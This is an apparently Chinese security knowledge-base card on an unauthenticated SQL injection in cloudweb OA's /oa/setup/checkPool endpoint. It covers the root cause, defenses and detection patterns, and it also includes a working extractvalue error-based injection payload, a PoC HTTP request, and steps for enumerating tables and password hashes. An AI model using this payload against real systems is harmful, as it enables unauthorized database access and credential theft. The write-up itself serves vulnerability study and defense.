---
id: web-generic-sqli-cloudweb-oa-checkpool-database-version-gate-concat
title: 云网OA /oa/setup/checkPool 的 database 参数按版本分支直接拼进 INFORMATION_SCHEMA 查询：extractvalue 报错注入回显
type: scenario
domain: web
path: web/generic/sqli
technique: checkpool-database-version-gate-concat-sqli
tags:
- java
- sqli
- jdbc-template
- error-based
- extractvalue
- oa
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T18:04:42+08:00'
  notes: 已对照原文及全部33图核对：checkPool 的 conn 默认库连通校验、Config 读 version、version<3 与 ==6.0 分支均将 database 字符串拼进 SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES，catch SQLException 经 responseUtil.getResultJson 回显报错、PrivilegeFilter 未登录分支 path.contains(/setup) 放行、PoC 请求与 XPATH 报错响应均与截图一致；无版本/CVE；无赛事名
url: /docs/web/generic/sqli/web-generic-sqli-cloudweb-oa-checkpool-database-version-gate-concat/
draft: false
kb_aliases:
- checkPool SQL 注入
- database 参数注入
- INFORMATION_SCHEMA 拼接查询
- extractvalue 报错注入
- setup 未授权接口注入
---

## 一句话结论

云网OA（cloudweb OA）的 `ApplicationController#checkPool(String database)` 在检测默认库连通后，按配置中的版本号分支（`version < 3`、`version == 6.0` 等）分别执行不同的建表/加字段逻辑，但每条分支都把请求参数 `database` 直接拼进 `"SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA = '" + database + "'"` 并交给 `JdbcTemplate.executeQuery`；`database` 无任何过滤，单引号闭合即可注入，且异常经统一响应（`responseUtil.getResultJson`）回显，可用 `extractvalue` 报错注入直接读出 `user()` 等数据。该接口在 `PrivilegeFilter` 白名单 `/setup` 前缀下，未登录即可访问。

## 原理

- **版本分支不改变拼接**：`checkPool` 先 `new Conn(Global.getDefaultDB())` 校验默认库，再从 `com.redmoon.oa.Config` 读 `version`（如 `6.1`），按版本进入不同分支（<3、==6.0 等）执行 `INFORMATION_SCHEMA` 查询或 `ALTER TABLE` 循环；无论哪个分支，`database` 都以字符串相加方式进入 SQL——版本门控只决定查什么，不决定是否安全。
- **错误统一回显**：`JdbcTemplate` 抛出的 SQL 异常被 `catch (SQLException e)` 捕获后 `return responseUtil.getResultJson(false, e.getMessage())`，把数据库原始报错带回客户端；配合 MySQL 的 `extractvalue`/`updatexml` 即可把子查询结果塞进报错文本。
- **未授权入口**：`PrivilegeFilter` 的未登录放行列表按 `path.contains(...)` 匹配，其中包含 `/setup`，因此 `/oa/setup/checkPool` 不需要会话。
- **为什么危险**：默认库账号通常权限较高，`INFORMATION_SCHEMA` 查询可直接枚举库表；报错注入可进一步 UNION 读账号口令表，或经 `FILE` 权限读写文件。

## 触发条件

- 目标为云网OA 对应版本，`/oa/setup/checkPool` 可达（安装后未移除 setup 路由）。
- `PrivilegeFilter` 仍以 `contains("/setup")` 放行未登录请求。
- 数据库账号开启报错（默认开启），且 `extractvalue` 可用（MySQL 5.1.5+）。

## 利用步骤

1. 访问 `POST /oa/setup/checkPool?database=test`，确认返回 JSON 且 `ret` 字段正常。
2. 构造报错注入读库名与用户：`database=test'and+(extractvalue(1,concat(0x7e,(select+user()),0x7e)))--+`，响应 `msg` 中出现 `XPATH syntax error: '~root@localhost~'`。
3. 替换子查询枚举 `database()`、表名、账号口令哈希；需要时用 `updatexml` 或布尔/时间盲注替代。
4. 记录响应作为证据；不要执行破坏性语句。

## PoC

```http
POST /oa/setup/checkPool?database=test'and+(extractvalue(1,concat(0x7e,(select+user()),0x7e)))--+ HTTP/1.1
Host: <target>
Content-Length: 2

```

响应（节选）：

```json
{"ret":0,"msg":"XPATH syntax error: '~root@localhost~'"}
```

## 变体与关联

- 同系统其它 setup 路由（updateUiSetup 的 fastjson、安装/重装参数）同样在 `/setup` 白名单下，见既有云网OA 相关卡。
- 变体：`database` 也可能被 `ALTER TABLE` 分支拼接（表名来自注入结果本身），属二阶利用面。
- 边界：需要默认库连接成功且版本配置可读；不同版本分支的查询语句略有差异，但拼接方式一致。

## 检测与防御

- 代码：所有 `INFORMATION_SCHEMA`/`ALTER TABLE` 语句使用 `?` 占位（schema 名可校验白名单）；禁止把请求参数拼进 SQL。
- 部署：安装完成后移除/禁用 `/oa/setup/*` 路由；`PrivilegeFilter` 的放行改为精确匹配并对 setup 组单独鉴权。
- 检测：`information_schema` 相关请求参数中出现引号/`extractvalue`/`updatexml`；`/setup` 路由的匿名访问日志。
